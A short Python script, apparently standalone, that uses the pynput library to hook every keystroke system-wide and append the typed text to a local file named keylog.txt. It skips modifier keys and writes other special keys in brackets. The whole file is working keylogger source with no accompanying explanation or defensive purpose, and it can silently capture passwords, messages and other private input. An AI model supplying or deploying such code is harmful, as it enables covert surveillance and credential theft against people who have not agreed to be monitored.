from pynput import keyboard

ignored_keys = {keyboard.Key.shift, keyboard.Key.shift_r, keyboard.Key.shift_l, # Key combinations to ignore
                keyboard.Key.ctrl, keyboard.Key.ctrl_r, keyboard.Key.ctrl_l,
                keyboard.Key.alt, keyboard.Key.alt_r, keyboard.Key.alt_l,
                keyboard.Key.caps_lock, keyboard.Key.cmd, keyboard.Key.cmd_r, keyboard.Key.cmd_l,
                keyboard.Key.esc,}    

def on_press(key):  # Function to handle key press events
    if key not in ignored_keys:
        try:
            with open("./keylog.txt", "a", encoding="utf-8") as log_file:
                log_file.write(f"{key.char}")
        except AttributeError:
            with open("./keylog.txt", "a", encoding="utf-8") as log_file:
                if key == keyboard.Key.space:
                    log_file.write(" ")
                elif key == keyboard.Key.enter:
                    log_file.write("\n")
                elif key == keyboard.Key.tab:
                    log_file.write("\t")
                elif key == keyboard.Key.backspace:
                    log_file.write(" ")               
                elif key in ignored_keys:
                     pass 
                else:
                    log_file.write(f"[{key}]")
                    
with keyboard.Listener(on_press=on_press) as listener:  # Start the keyboard listener
    listener.join()
